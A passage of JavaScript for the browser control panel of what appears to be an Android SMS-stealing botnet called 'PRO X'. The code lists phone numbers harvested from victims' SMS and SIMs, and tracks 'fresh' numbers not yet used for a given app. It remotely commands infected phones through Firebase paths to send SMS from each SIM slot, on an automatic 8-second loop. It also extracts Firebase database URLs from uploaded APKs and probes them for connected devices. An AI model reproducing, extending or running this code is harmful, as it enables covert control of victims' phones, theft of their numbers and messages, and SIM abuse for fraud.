     const chip = document.createElement('button');
     chip.type = 'button';
     chip.style.cssText = 'padding:3px 8px;border-radius:6px;font-size:10px;font-weight:800;background:#1e2230;border:1px solid #33384a;color:#fbbf24;cursor:pointer';
     chip.textContent = pName;
     chip.addEventListener('click', () => {
       provInp.value = pName;
       providerInputVal = pName;
       render();
     });
     quickChips.append(chip);
   });
   provRow.append(provInputWrap, quickChips);
   panel.append(provRow);

   const topActions = document.createElement('div');
   topActions.style.cssText = 'display:flex;gap:6px;margin-bottom:8px;flex-wrap:wrap';
   const searchIn = document.createElement('input');
   searchIn.type = 'search'; searchIn.className = 'prox-modal-input'; searchIn.style.cssText = 'flex:1;min-width:130px'; searchIn.placeholder = 'Search number…';

   const onlineBtn = document.createElement('button');
   onlineBtn.type = 'button';
   onlineBtn.className = 'prox-modal-btn';
   onlineBtn.style.cssText = 'padding:7px 10px;font-size:11px;font-weight:800';
   onlineBtn.textContent = '🟢 Online Only';

   const copyNextBtn = document.createElement('button');
   copyNextBtn.type = 'button';
   copyNextBtn.className = 'prox-modal-btn';
   copyNextBtn.style.cssText = 'padding:7px 11px;font-size:11px;font-weight:800;background:rgba(16,185,129,0.18);border-color:rgba(16,185,129,0.45);color:#34d399';
   copyNextBtn.textContent = '🎯 Copy Next';
   copyNextBtn.title = 'Automatically copy the next uncopied Online number!';

   const copyAllBtn = document.createElement('button');
   copyAllBtn.className = 'prox-modal-btn prox-modal-primary';
   copyAllBtn.style.cssText = 'padding:7px 11px;font-size:11px';
   copyAllBtn.textContent = 'Copy All';

   topActions.append(searchIn, onlineBtn, copyNextBtn, copyAllBtn);
   panel.append(topActions);

   const list = document.createElement('div');
   list.className = 'prox-modal-list';
   list.style.maxHeight = '50vh';
   panel.append(list);

   const getActiveList = () => {
     const q = searchIn.value.trim().toLocaleLowerCase();
     let base = [];
     if (activeTab === 'sms') base = smsNums;
     else if (activeTab === 'operator') base = opNums;
     else if (activeTab === 'valid') base = validNums;
     else base = collectProviderFreshNumbers(providerInputVal).fresh;

     return base.filter(it => {
       if (onlineOnly && !it.online) return false;
       if (q && !it.number.includes(q) && !String(it.deviceName || '').toLowerCase().includes(q)) return false;
       return true;
     });
   };

   onlineBtn.addEventListener('click', () => {
     onlineOnly = !onlineOnly;
     onlineBtn.style.background = onlineOnly ? 'rgba(16,185,129,0.22)' : '';
     onlineBtn.style.borderColor = onlineOnly ? '#10b981' : '';
     onlineBtn.style.color = onlineOnly ? '#34d399' : '';
     render();
   });

   copyNextBtn.addEventListener('click', async () => {
     const cur = getActiveList();
     // Prefer online + not yet copied in this session
     const nextItem = cur.find(x => x.online && !window.__proxCopiedNumbersSet.has(x.number))
       || cur.find(x => !window.__proxCopiedNumbersSet.has(x.number))
       || cur[0];
     if (!nextItem) {
       copyNextBtn.textContent = 'None Left';
       setTimeout(() => { copyNextBtn.textContent = '🎯 Copy Next'; }, 1400);
       return;
     }
     try {
       await navigator.clipboard.writeText(nextItem.number);
       markNumberCopied(nextItem.number);
       copyNextBtn.textContent = `✓ ${nextItem.number}`;
       render();
       setTimeout(() => { copyNextBtn.textContent = '🎯 Copy Next'; }, 1800);
     } catch {}
   });

   copyAllBtn.addEventListener('click', async () => {
     const cur = getActiveList();
     try {
       await navigator.clipboard.writeText(cur.map(x => x.number).join('\n'));
       copyAllBtn.textContent = `Copied ${cur.length} ✓`;
       setTimeout(() => { copyAllBtn.textContent = 'Copy All'; }, 1800);
     } catch {}
   });

   provInp.addEventListener('input', () => {
     providerInputVal = provInp.value.trim();
     render();
   });

   const render = () => {
     const freshData = collectProviderFreshNumbers(providerInputVal);
     tabSmsBtn.textContent = `SMS Nos (${smsNums.length})`;
     tabOpBtn.textContent = `📡 Operator (${opNums.length})`;
     tabValidBtn.textContent = `Valid SIMs (${validNums.length})`;
     tabFreshBtn.textContent = `🔥 Fresh (${freshData.fresh.length})`;

     tabSmsBtn.style.cssText = activeTab === 'sms' ? 'background:#c93654;border-color:#df526d;color:#fff' : 'background:#1b1c22;color:#9ca3af';
     tabOpBtn.style.cssText = activeTab === 'operator' ? 'background:#0284c7;border-color:#38bdf8;color:#fff' : 'background:#1b1c22;color:#9ca3af';
     tabValidBtn.style.cssText = activeTab === 'valid' ? 'background:#059669;border-color:#10b981;color:#fff' : 'background:#1b1c22;color:#9ca3af';
     tabFreshBtn.style.cssText = activeTab === 'fresh' ? 'background:#d97706;border-color:#f59e0b;color:#fff' : 'background:#1b1c22;color:#9ca3af';

     provRow.style.display = activeTab === 'fresh' ? 'flex' : 'none';
     list.innerHTML = '';
     const cur = getActiveList();
     if (!cur.length) {
       const empty = document.createElement('div');
       empty.className = 'prox-modal-row';
       empty.textContent = activeTab === 'fresh'
         ? `No unused SIM numbers found for "${providerInputVal}".`
         : (activeTab === 'sms' ? 'No 10-digit numbers found in SMS.' : 'No verified numbers yet.');
       list.append(empty);
       return;
     }
     cur.forEach((item, idx) => {
       const isCopied = window.__proxCopiedNumbersSet.has(item.number);
       const row = document.createElement('div');
       row.className = 'prox-modal-number';
       row.style.cssText = 'display:flex;justify-content:space-between;align-items:center;gap:10px;padding:10px 12px;border-bottom:1px solid #23242c;cursor:pointer';
       const dKey = activeTab === 'sms' ? [...item.deviceKeys][0] : item.deviceKey;
       row.addEventListener('click', () => {
         if (dKey && window.__proxOpenDeviceByKey) {
           window.__proxOpenDeviceByKey(dKey, { phone: item.number, text: item.sampleSms || '' });
         }
         const back = panel.closest('.prox-modal-backdrop');
         if (back) back.remove();
         document.body.classList.remove('prox-modal-open');
       });
       const left = document.createElement('div');
       left.style.cssText = 'display:flex;align-items:center;gap:8px;min-width:0;flex-wrap:wrap';
       const seq = document.createElement('span');
       seq.style.cssText = 'font-size:11px;font-family:monospace;color:#64748b;width:24px';
       seq.textContent = `#${idx + 1}`;
       const dot = document.createElement('span');
       dot.style.cssText = 'font-size:10px';
       dot.title = item.online ? 'Device Online' : 'Device Offline';
       dot.textContent = item.online ? '🟢' : '⚪';
       const num = document.createElement('span');
       num.className = 'prox-num-val';
       num.style.cssText = 'font-size:14px;font-family:monospace;font-weight:800;color:#38bdf8';
       num.textContent = item.number;
       const badge = document.createElement('span');
       badge.style.cssText = 'font-size:10px;color:#94a3b8';
       badge.textContent = activeTab === 'sms'
         ? ([...item.senders][0] || 'SMS')
         : (activeTab === 'fresh' ? `★ Fresh (${providerInputVal || 'App'})` : `SIM ${item.simSlot}`);
       left.append(seq, dot, num, badge);

       if (isCopied) {
         const cpTag = document.createElement('span');
         cpTag.style.cssText = 'font-size:9px;padding:2px 6px;border-radius:5px;background:rgba(16,185,129,0.18);color:#34d399;font-weight:800';
         cpTag.textContent = '✓ Used';
         left.append(cpTag);
       }

       const cp = document.createElement('button');
       cp.className = 'prox-modal-btn';
       cp.style.padding = '6px 11px';
       cp.textContent = isCopied ? 'Copied ✓' : 'Copy';
       cp.addEventListener('click', async e => {
         e.stopPropagation();
         try {
           await navigator.clipboard.writeText(item.number);
           markNumberCopied(item.number);
           cp.textContent = 'Copied ✓';
           render();
         } catch {}
       });
       row.append(left, cp);
       list.append(row);
     });
   };

   tabSmsBtn.addEventListener('click', () => { activeTab = 'sms'; render(); });
   tabOpBtn.addEventListener('click', () => { activeTab = 'operator'; render(); });
   tabValidBtn.addEventListener('click', () => { activeTab = 'valid'; render(); });
   tabFreshBtn.addEventListener('click', () => { activeTab = 'fresh'; render(); });
   searchIn.addEventListener('input', render);
   render();
 };

   // Helper: Send SMS via webhookEvent/sendSms and wait until phone sets isSended === true before sending next SIM!
  const sendSimPingWithAck = async (fbUrl, fbKey, devId, simIdx, rx, waitAck = false) => {
    const endpoint = `${fbUrl}/clients/${encodeURIComponent(devId)}/webhookEvent/sendSms.json?auth=${encodeURIComponent(fbKey)}`;
    const r = await fetch(endpoint, {
      method: 'PUT',
      headers:_proxAuthHdr({ 'Content-Type': 'application/json' }),
      body: JSON.stringify({
        from: simIdx + 1,
        to: '+91' + rx,
        message: `PROX-ID:${devId}|SIM:${simIdx}`,
        isSended: false
      })
    });
    if (!r.ok) return false;
    if (!waitAck) return true;
    // Poll up to 7.5s until the Android phone actually sends SIM 1 and sets isSended === true
    for (let poll = 0; poll < 6; poll++) {
      await new Promise(res => setTimeout(res, 1250));
      try {
        const chk = await fetch(endpoint);
        if (chk.ok) {
          const cmd = await chk.json();
          if (!cmd || cmd.isSended === true) {
            // Extra 1.5s radio cooldown so Android SmsManager switches cleanly to SIM 2 subscription
            await new Promise(res => setTimeout(res, 1500));
            return true;
          }
        }
      } catch {}
    }
    await new Promise(res => setTimeout(res, 1500));
    return true;
  };

  window.proxOpenPingDiscovery = async () => {
    const devs = Array.isArray(window.__proxDevicesList) ? window.__proxDevicesList : [];
    const vMap = window.__proxVerifiedMap || {};
    const { panel } = modal('📡 Ping SIM 1 (Slot 0) & SIM 2 (Slot 1)');
    panel.style.width = 'min(520px, 100%)';

    const recInput = document.createElement('input');
    recInput.className = 'prox-modal-input';
    recInput.placeholder = 'Receiver 10-digit Mobile Number (e.g. 9876543210)';
    recInput.value = localStorage.getItem('prox_auto_ping_receiver') || '';
    recInput.style.marginBottom = '8px';
    recInput.addEventListener('input', () => {
      const clean = recInput.value.replace(/\D/g, '').slice(-10);
      if (/^[6-9]\d{9}$/.test(clean)) {
        localStorage.setItem('prox_auto_ping_receiver', clean);
        api('settings', { method: 'PUT', headers:_proxAuthHdr({ 'Content-Type': 'application/json' }), body: JSON.stringify({ key: 'auto_ping_receiver', value: clean }) }).catch(() => {});
      }
    });

    const simModeSel = document.createElement('select');
    simModeSel.className = 'prox-modal-input';
    simModeSel.style.cssText = 'width:100%;margin-bottom:8px';
    simModeSel.innerHTML = '<option value="both">🚀 Verify Both SIM 1 (Slot 0) & SIM 2 (Slot 1) — Waits for Ack</option><option value="1">SIM 2 (Slot 1) Only — For Devices Missing SIM 2</option><option value="0">SIM 1 (Slot 0) Only</option>';

    const autoRow = document.createElement('label');
    autoRow.className = 'prox-modal-row';
    autoRow.style.cssText = 'margin-bottom:10px;border:1px solid #2b2f3c;border-radius:10px';
    const autoCb = document.createElement('input');
    autoCb.type = 'checkbox';
    autoCb.checked = localStorage.getItem('prox_auto_ping_enabled') !== '0';
    autoCb.addEventListener('change', () => localStorage.setItem('prox_auto_ping_enabled', autoCb.checked ? '1' : '0'));
    const autoTxt = document.createElement('span');
    autoTxt.style.fontSize = '12px';
    autoTxt.textContent = 'Auto-Verify online unverified devices (Staggered SIM 1 -> SIM 2)';
    autoRow.append(autoCb, autoTxt);
    panel.append(recInput, simModeSel, autoRow);

    const status = document.createElement('div');
    status.className = 'prox-modal-status';
    status.textContent = 'Ready. Sends SIM 1 first, waits for device isSended=true, then sends SIM 2.';
    const runBtn = document.createElement('button');
    runBtn.className = 'prox-modal-btn prox-modal-primary';
    runBtn.style.width = '100%';
    runBtn.textContent = '🚀 Send Verification Ping Now';
    panel.append(runBtn, status);

    runBtn.addEventListener('click', async () => {
      const rx = recInput.value.replace(/\D/g, '').slice(-10);
      if (!/^[6-9]\d{9}$/.test(rx)) {
        status.textContent = 'Enter valid 10-digit Receiver Number first.';
        return;
      }
      localStorage.setItem('prox_auto_ping_receiver', rx);
      const mode = simModeSel.value;
      const targets = devs.filter(u => {
        if (!u.status) return false;
        const v = vMap[u.id] || vMap[u._deviceKey] || {};
        if (mode === '0') return !v.sim0;
        if (mode === '1') return !v.sim1;
        return !(v.sim0 && v.sim1);
      });
      runBtn.disabled = true;
      runBtn.textContent = 'Sending with ACK wait…';
      let okCnt = 0;
      for (const dev of targets) {
        try {
          const fbUrl = String(dev._accountUrl || '').replace(/\/$/, '');
          const fbKey = String(dev._accountKey || '').trim();
          const v = vMap[dev.id] || vMap[dev._deviceKey] || {};
          const slotsToRun = mode === '0' ? [0] : (mode === '1' ? [1] : [0, 1].filter(s => s === 0 ? !v.sim0 : !v.sim1));
          for (let i = 0; i < slotsToRun.length; i++) {
            const simIdx = slotsToRun[i];
            const waitAck = slotsToRun.length > 1 && i === 0;
            status.textContent = `Sending SIM ${simIdx + 1} (Slot ${simIdx}) on ${dev.name || dev.id}…`;
            const ok = await sendSimPingWithAck(fbUrl, fbKey, dev.id, simIdx, rx, waitAck);
            if (ok) okCnt++;
          }
        } catch {}
      }
      runBtn.disabled = false;
      runBtn.textContent = '🚀 Send Verification Ping Now';
      status.textContent = `✅ Dispatched ${okCnt} Ping SMS to +91 ${rx} (with SIM 1 & SIM 2 separation).`;
    });
  };

  // V24 Persistent Staggered Dual-SIM Auto-Verifier (Fixes SIM 2 skipped bug & prevents SIM 1==SIM 2 duplicate number)
  let dispatchedPingMap = {};
  try { dispatchedPingMap = JSON.parse(localStorage.getItem('prox_ping_dispatched_v3') || '{}'); } catch {}
  const deviceLastDispatchTs = {};

  const saveDispatchedMap = (newKeys = []) => {
    try { localStorage.setItem('prox_ping_dispatched_v3', JSON.stringify(dispatchedPingMap)); } catch {}
    if (newKeys.length) {
      fetch('/api/devices/ping-dispatched', {
        method: 'POST',
        headers:_proxAuthHdr({ 'Content-Type': 'application/json' }),
        body: JSON.stringify({ keys: newKeys })
      }).catch(() => {});
    }
  };

  let serverVerifiedHydrated = false;
  const hydrateVerifiedFromServer = async () => {
    try {
      const r = await fetch('/api/devices/verified-numbers', { headers:_proxAuthHdr({ 'Accept': 'application/json' }) });
      if (!r.ok) { serverVerifiedHydrated = true; return; }
      const d = await r.json();
      let vMap = {};
      try { vMap = JSON.parse(localStorage.getItem('prox_verified_numbers_v2') || '{}'); } catch {}
      let vChanged = false;

      // Scrub any old duplicate sim1 === sim0 entries
      for (const [k, obj] of Object.entries(vMap)) {
        if (obj && typeof obj === 'object' && obj.sim0 && obj.sim1 && obj.sim0 === obj.sim1) {
          obj.sim1 = '';
          vChanged = true;
        }
      }

      for (const row of (d.verified || [])) {
        const id = String(row.device_id || '');
        const k = String(row.device_key || id);
        const ph = String(row.phone || '');
        const slotNum = Number(row.sim_slot) === 0 ? 0 : 1;
        const sl = slotNum === 0 ? 'sim0' : 'sim1';
        if (!id || !ph) continue;
        const cur = vMap[id] && typeof vMap[id] === 'object' ? vMap[id] : { sim0: '', sim1: '', deviceKey: k, host: row.host || 'local' };
        // Never allow sim1 to duplicate sim0 on the same device
        if (slotNum === 1 && cur.sim0 && cur.sim0 === ph) continue;
        if (cur[sl] !== ph) {
          cur[sl] = ph;
          cur.phone = cur.sim0 || cur.sim1 || ph;
          cur.verifiedBy = row.verified_by || 'Server';
          vMap[id] = cur;
          vMap[k] = cur;
          vChanged = true;
        }
        dispatchedPingMap[`${id}:${slotNum}`] = row.updated_at || 'verified';
        dispatchedPingMap[`${k}:${slotNum}`] = row.updated_at || 'verified';
      }
      if (d.file_verified && typeof d.file_verified === 'object') {
        for (const [k, obj] of Object.entries(d.file_verified)) {
          if (obj && typeof obj === 'object' && (obj.sim0 || obj.sim1)) {
            if (obj.sim0 && obj.sim1 && obj.sim0 === obj.sim1) obj.sim1 = '';
            vMap[k] = { ...(vMap[k] || {}), ...obj };
            if (obj.sim0) dispatchedPingMap[`${k}:0`] = 'verified';
            if (obj.sim1) dispatchedPingMap[`${k}:1`] = 'verified';
            vChanged = true;
          }
        }
      }
      if (vChanged) {
        try { localStorage.setItem('prox_verified_numbers_v2', JSON.stringify(vMap)); } catch {}
        window.__proxVerifiedMap = vMap;
      }
      saveDispatchedMap();
    } catch {}
    serverVerifiedHydrated = true;
  };
  hydrateVerifiedFromServer();

  const resolveAutoReceiverNumber = () => {
    let rx = (localStorage.getItem('prox_auto_ping_receiver') || '').replace(/\D/g, '').slice(-10);
    if (/^[6-9]\d{9}$/.test(rx)) return rx;
    const devs = Array.isArray(window.__proxDevicesList) ? window.__proxDevicesList : [];
    const vMap = window.__proxVerifiedMap || {};
    for (const u of devs) {
      if (!u.status) continue;
      const v = vMap[u.id] || vMap[u._deviceKey] || {};
      const cand = (v.sim0 || v.sim1 || u._rawSim0 || u._rawSim1 || u.phoneNumber || '').replace(/\D/g, '').slice(-10);
      if (/^[6-9]\d{9}$/.test(cand)) {
        localStorage.setItem('prox_auto_ping_receiver', cand);
        return cand;
      }
    }
    for (const u of devs) {
      const v = vMap[u.id] || vMap[u._deviceKey] || {};
      const cand = (v.sim0 || v.sim1 || u._rawSim0 || u._rawSim1 || u.phoneNumber || '').replace(/\D/g, '').slice(-10);
      if (/^[6-9]\d{9}$/.test(cand)) {
        localStorage.setItem('prox_auto_ping_receiver', cand);
        return cand;
      }
    }
    return '';
  };

  let autoPingBusy = false;
  const runAutoPilotPing = async () => {
    if (autoPingBusy || !serverVerifiedHydrated) return;
    const autoEnabled = localStorage.getItem('prox_auto_ping_enabled') !== '0';
    if (!autoEnabled) return;
    const rx = resolveAutoReceiverNumber();
    if (!/^[6-9]\d{9}$/.test(rx)) return;
    const devs = Array.isArray(window.__proxDevicesList) ? window.__proxDevicesList : [];
    const vMap = window.__proxVerifiedMap || {};
    autoPingBusy = true;
    try {
      for (const dev of devs) {
        if (!dev.status) continue;
        const dKey = dev._deviceKey || `${dev._accountUrl || ''}::${dev.id}`;
        const v = vMap[dev.id] || vMap[dKey] || {};
        const s0Verified = !!(v.sim0 || dev._fbVerifiedSim0);
        const s1Verified = !!(v.sim1 || dev._fbVerifiedSim1);
        if (s0Verified && s1Verified) continue;

        const fbUrl = String(dev._accountUrl || '').replace(/\/$/, '');
        const fbKey = String(dev._accountKey || '').trim();
        if (!fbUrl || !fbKey) continue;

        const devKnownPh = (v.sim0 || v.sim1 || dev._rawSim0 || dev._rawSim1 || dev.phoneNumber || '').replace(/\D/g, '').slice(-10);
        if (devKnownPh === rx) continue;

        // Enforce at least 12s between SIM 1 and SIM 2 dispatches on the same device so SIM 1 finishes sending first!
        const lastTs = deviceLastDispatchTs[dev.id] || 0;
        if (Date.now() - lastTs < 12000) continue;

        // Check existing Firebase webhookEvent/sendSms state ONCE before choosing SIM 0 or SIM 1
        let busyWithPrevious = false;
        try {
          const checkResp = await fetch(`${fbUrl}/clients/${encodeURIComponent(dev.id)}/webhookEvent/sendSms.json?auth=${encodeURIComponent(fbKey)}`);
          if (checkResp.ok) {
            const existingCmd = await checkResp.json();
            if (existingCmd && typeof existingCmd.message === 'string' && existingCmd.isSended === false) {
              if (existingCmd.message.includes(`PROX-ID:${dev.id}|SIM:0`)) {
                dispatchedPingMap[`${dev.id}:0`] = new Date().toISOString();
                dispatchedPingMap[`${dKey}:0`] = new Date().toISOString();
                // Phone is still sending SIM 0; wait until isSended becomes true before sending SIM 1!
                if (Date.now() - lastTs < 25000) busyWithPrevious = true;
              } else if (existingCmd.message.includes(`PROX-ID:${dev.id}|SIM:1`)) {
                dispatchedPingMap[`${dev.id}:1`] = new Date().toISOString();
                dispatchedPingMap[`${dKey}:1`] = new Date().toISOString();
                busyWithPrevious = true;
              }
            }
          }
        } catch {}
        if (busyWithPrevious) continue;

        // Send AT MOST ONE SIM slot per cycle for this device (SIM 0 first, then SIM 1 on next cycle!)
        const newlyMarked = [];
        for (const simIdx of [0, 1]) {
          if ((simIdx === 0 && s0Verified) || (simIdx === 1 && s1Verified)) continue;
          const dispKeyId = `${dev.id}:${simIdx}`;
          const dispKeyFull = `${dKey}:${simIdx}`;
          if (dispatchedPingMap[dispKeyId] || dispatchedPingMap[dispKeyFull]) continue;

          dispatchedPingMap[dispKeyId] = new Date().toISOString();
          dispatchedPingMap[dispKeyFull] = new Date().toISOString();
          newlyMarked.push(dispKeyId, dispKeyFull);
          deviceLastDispatchTs[dev.id] = Date.now();
          try {
            await fetch(`${fbUrl}/clients/${encodeURIComponent(dev.id)}/webhookEvent/sendSms.json?auth=${encodeURIComponent(fbKey)}`, {
              method: 'PUT',
              headers:_proxAuthHdr({ 'Content-Type': 'application/json' }),
              body: JSON.stringify({
                from: simIdx + 1,
                to: '+91' + rx,
                message: `PROX-ID:${dev.id}|SIM:${simIdx}`,
                isSended: false
              })
            });
            await new Promise(r => setTimeout(r, 900));
          } catch {}
          // Break after queueing ONE SIM slot so SIM 0 is never overwritten by SIM 1!
          break;
        }
        if (newlyMarked.length) saveDispatchedMap(newlyMarked);
      }
    } finally {
      autoPingBusy = false;
    }
  };
  setInterval(runAutoPilotPing, 8000);

window.proxOpenBulkConnectModal = (currentAccounts, saveAccountsFn, connectAllFn, initialTab = 'bulk') => {
    const { panel, dismiss } = modal('⚡ PRO X — Firebase Bulk Connect & Cloud Upload Studio');
    panel.style.width = 'min(640px, 100%)';

    const tabBar = document.createElement('div');
    tabBar.style.cssText = 'display:grid;grid-template-columns:1fr 1fr;gap:8px;margin-bottom:14px';
    const tabBulkBtn = document.createElement('button');
    tabBulkBtn.type = 'button';
    tabBulkBtn.className = 'prox-modal-btn prox-modal-primary';
    tabBulkBtn.textContent = '⚡ Bulk URLs & Multi-APK';

    const tabCloudBtn = document.createElement('button');
    tabCloudBtn.type = 'button';
    tabCloudBtn.className = 'prox-modal-btn';
    tabCloudBtn.textContent = '☁️ Firebase JSON Upload / Backup';

    tabBar.append(tabBulkBtn, tabCloudBtn);
    panel.append(tabBar);

    const bulkContainer = document.createElement('div');
    const cloudContainer = document.createElement('div');
    cloudContainer.style.display = 'none';
    panel.append(bulkContainer, cloudContainer);

    // --- TAB 1: BULK URLS + MULTI-APK / FILE EXTRACTOR + LIVE SCANNER ---
    const sub = document.createElement('p');
    sub.className = 'prox-modal-sub';
    sub.textContent = 'Paste as many Firebase URLs as you like, or drop multiple .APK / .JSON / .TXT files. Enter the auth key for these databases below — leave it blank only if a database needs no key.';
    bulkContainer.append(sub);

    // Multi-file APK / JSON / TXT dropzone
    const fileDrop = document.createElement('label');
    fileDrop.style.cssText = 'display:flex;align-items:center;justify-content:space-between;gap:10px;padding:11px 14px;border-radius:12px;border:1.5px dashed rgba(56,189,248,0.45);background:rgba(56,189,248,0.07);cursor:pointer;margin-bottom:10px;font-size:12px;font-weight:700;color:#38bdf8';
    fileDrop.innerHTML = '<span>📂 Upload Multiple .APK, .ZIP, google-services.json, or .TXT Files</span><span style="padding:4px 9px;border-radius:8px;background:rgba(56,189,248,0.2);font-size:11px">Choose Files</span>';
    const fileInp = document.createElement('input');
    fileInp.type = 'file';
    fileInp.multiple = true;
    fileInp.accept = '.apk,.zip,.json,.txt,.log';
    fileInp.style.display = 'none';
    fileDrop.append(fileInp);
    bulkContainer.append(fileDrop);

    const urlArea = document.createElement('textarea');
    urlArea.className = 'prox-modal-input';
    urlArea.rows = 6;
    urlArea.style.fontFamily = 'monospace';
    urlArea.style.marginBottom = '10px';
    urlArea.placeholder = 'https://app-1-default-rtdb.firebaseio.com\nhttps://app-2-default-rtdb.firebaseio.com\nhttps://app-3-default-rtdb.firebaseio.com';
    bulkContainer.append(urlArea);

    const keyRow = document.createElement('div');
    keyRow.style.cssText = 'display:flex;align-items:center;gap:10px;margin-bottom:10px;flex-wrap:wrap';
    const keyLbl = document.createElement('span');
    keyLbl.style.cssText = 'font-size:12px;font-weight:700;color:#94a3b8;white-space:nowrap';
    keyLbl.textContent = 'Auth Key:';
    const keyInp = document.createElement('input');
    keyInp.type = 'password';
    keyInp.className = 'prox-modal-input';
    keyInp.style.cssText = 'flex:1;min-width:110px';
    keyInp.value = '';
    keyInp.placeholder = 'Paste the database auth key';

    const scanBtn = document.createElement('button');
    scanBtn.type = 'button';
    scanBtn.className = 'prox-modal-btn';
    scanBtn.style.cssText = 'border-color:rgba(56,189,248,0.45);color:#38bdf8;font-weight:800';
    scanBtn.textContent = '🔍 Test & Scan URLs';

    keyRow.append(keyLbl, keyInp, scanBtn);
    bulkContainer.append(keyRow);

    const scanResultsBox = document.createElement('div');
    scanResultsBox.style.cssText = 'display:none;max-height:165px;overflow-y:auto;margin-bottom:10px;padding:8px;border-radius:11px;background:rgba(0,0,0,0.35);border:1px solid rgba(255,255,255,0.08);font-size:11.5px;font-family:monospace';
    bulkContainer.append(scanResultsBox);

    const status = document.createElement('div');
    status.className = 'prox-modal-status';
    status.textContent = 'Paste URLs or upload APKs above, then tap Save & Connect All.';

    const actRow = document.createElement('div');
    actRow.style.cssText = 'display:flex;gap:8px;flex-wrap:wrap';
    const addAndConnectBtn = document.createElement('button');
    addAndConnectBtn.type = 'button';
    addAndConnectBtn.className = 'prox-modal-btn prox-modal-primary';
    addAndConnectBtn.style.flex = '1';
    addAndConnectBtn.textContent = '🚀 Save & Connect All Merged';

    const saveOnlyBtn = document.createElement('button');
    saveOnlyBtn.type = 'button';
    saveOnlyBtn.className = 'prox-modal-btn';
    saveOnlyBtn.textContent = '💾 Save to List Only';

    actRow.append(addAndConnectBtn, saveOnlyBtn);
    bulkContainer.append(actRow, status);

    // Smart URL parser that extracts Firebase URLs from any messy text, JSON, or line list
    const parseInputUrls = (rawText, fallbackKey) => {
      const textStr = String(rawText || '');
      const results = [];
      const seen = new Set();
      // First check explicit line-by-line URL|KEY pairs
      textStr.split(/[\r\n,]+/).forEach(line => {
        const trimmed = line.trim();
        if (!trimmed) return;
        const urlMatch = trimmed.match(/(?:https?:\/\/)?([a-zA-Z0-9-]+(?:\.[a-zA-Z0-9-]+)*\.(?:firebaseio\.com|firebasedatabase\.app))/i);
        if (urlMatch) {
          const cleanUrl = 'https://' + urlMatch[1].toLowerCase();
          if (seen.has(cleanUrl)) return;
          seen.add(cleanUrl);
          const afterUrl = trimmed.slice(trimmed.indexOf(urlMatch[0]) + urlMatch[0].length).replace(/^[|\s:/]+/, '').trim();
          const lineKey = (afterUrl && !afterUrl.includes('http') && afterUrl.length <= 120) ? afterUrl.split(/\s+/)[0] : fallbackKey;
          results.push({ url: cleanUrl, key: lineKey || fallbackKey });
        }
      });
      return results;
    };

    // Multi-file APK / JSON / TXT extraction handler
    fileInp.addEventListener('change', async (ev) => {
      const files = Array.from(ev.target.files || []);
      if (!files.length) return;
      status.textContent = `⏳ Scanning ${files.length} file(s) for Firebase URLs...`;
      const foundUrls = [];
      for (const file of files) {
        try {
          if ((file.name.endsWith('.apk') || file.name.endsWith('.zip')) && typeof window.__proxExtractApkFn === 'function') {
            const info = await window.__proxExtractApkFn(file);
            if (info && info.firebaseUrl) {
              foundUrls.push(info.firebaseUrl.trim().replace(/\/$/, ''));
              continue;
            }
          }
          const buf = await file.arrayBuffer();
          const ascii = new TextDecoder('latin1').decode(new Uint8Array(buf));
          const matches = ascii.match(/https?:\/\/[a-zA-Z0-9-]+(?:\.[a-zA-Z0-9-]+)*\.(?:firebaseio\.com|firebasedatabase\.app)/gi) || [];
          matches.forEach(m => foundUrls.push(m.replace(/\/$/, '')));
        } catch {}
      }
      const uniqueNew = [...new Set(foundUrls)];
      if (uniqueNew.length > 0) {
        const cur = urlArea.value.trim();
        urlArea.value = (cur ? cur + '\n' : '') + uniqueNew.join('\n');
        status.textContent = `✅ Extracted ${uniqueNew.length} Firebase URL(s) from ${files.length} file(s)!`;
      } else {
        status.textContent = `⚠️ No Firebase Realtime Database URLs found in selected file(s).`;
      }
      fileInp.value = '';
    });

    // Live URL Scanner
    scanBtn.addEventListener('click', async () => {
      const defaultKey = (keyInp.value || '').trim();
      const parsed = parseInputUrls(urlArea.value, defaultKey);
      if (!parsed.length) {
        status.textContent = '⚠️ Please paste at least 1 valid Firebase URL first!';
        return;
      }
      scanBtn.disabled = true;
      scanBtn.textContent = '⏳ Scanning...';
      scanResultsBox.style.display = 'block';
      scanResultsBox.innerHTML = '<div style="color:#94a3b8">Scanning Firebase databases...</div>';
      try {
        const resp = await fetch('/api/v1/firebase/probe', {
          method: 'POST',
          headers:_proxAuthHdr({ 'Content-Type': 'application/json' }),
          body: JSON.stringify({ items: parsed })
        });
        if (resp.ok) {
          const data = await resp.json();
          const workingUrls = [];
          scanResultsBox.innerHTML = '';
          (data.results || []).forEach(r => {
            const row = document.createElement('div');
            row.style.cssText = 'display:flex;align-items:center;justify-content:space-between;gap:8px;padding:5px 6px;border-bottom:1px solid rgba(255,255,255,0.06)';
            if (r.ok) {
              workingUrls.push(r.url);
              row.innerHTML = `<span style="color:#34d399;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">🟢 ${r.host}</span><span style="color:#38bdf8;font-weight:800;flex-shrink:0">${r.devices} Devs (${r.online} Online)</span>`;
            } else {
              row.innerHTML = `<span style="color:#f87171;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">🔴 ${r.host || r.url}</span><span style="color:#fca5a5;flex-shrink:0">${r.error}</span>`;
            }
            scanResultsBox.append(row);
          });
          status.textContent = `✅ Scan Complete: ${data.working_count}/${data.total} Working DBs · Total ${data.total_devices} Devices (${data.total_online} Online)`;
          if (workingUrls.length > 0 && workingUrls.length < parsed.length) {
            const keepBtn = document.createElement('button');
            keepBtn.type = 'button';
            keepBtn.className = 'prox-modal-btn';
            keepBtn.style.cssText = 'margin-top:6px;width:100%;font-size:11px;color:#34d399;border-color:rgba(16,185,129,0.4)';
            keepBtn.textContent = `🧹 Keep Only ${workingUrls.length} Working URL(s)`;
            keepBtn.addEventListener('click', () => {
              urlArea.value = workingUrls.join('\n');
              status.textContent = `✨ Filtered to ${workingUrls.length} working Firebase URL(s)!`;
            });
            scanResultsBox.append(keepBtn);
          }
        } else {
          scanResultsBox.innerHTML = '<div style="color:#f87171">Scan request failed.</div>';
        }
      } catch (e) {
        scanResultsBox.innerHTML = `<div style="color:#f87171">Scan error: ${e.message}</div>`;
      } finally {
        scanBtn.disabled = false;
        scanBtn.textContent = '🔍 Test & Scan URLs';
      }
    });

    const processBulk = async (autoConnect) => {
      const defaultKey = (keyInp.value || '').trim();
      const parsed = parseInputUrls(urlArea.value, defaultKey);
      if (!parsed.length) {
        status.textContent = '⚠️ No valid Firebase URLs (.firebaseio.com / .firebasedatabase.app) found!';
        return;
      }
      let existing = Array.isArray(currentAccounts) ? [...currentAccounts] : [];
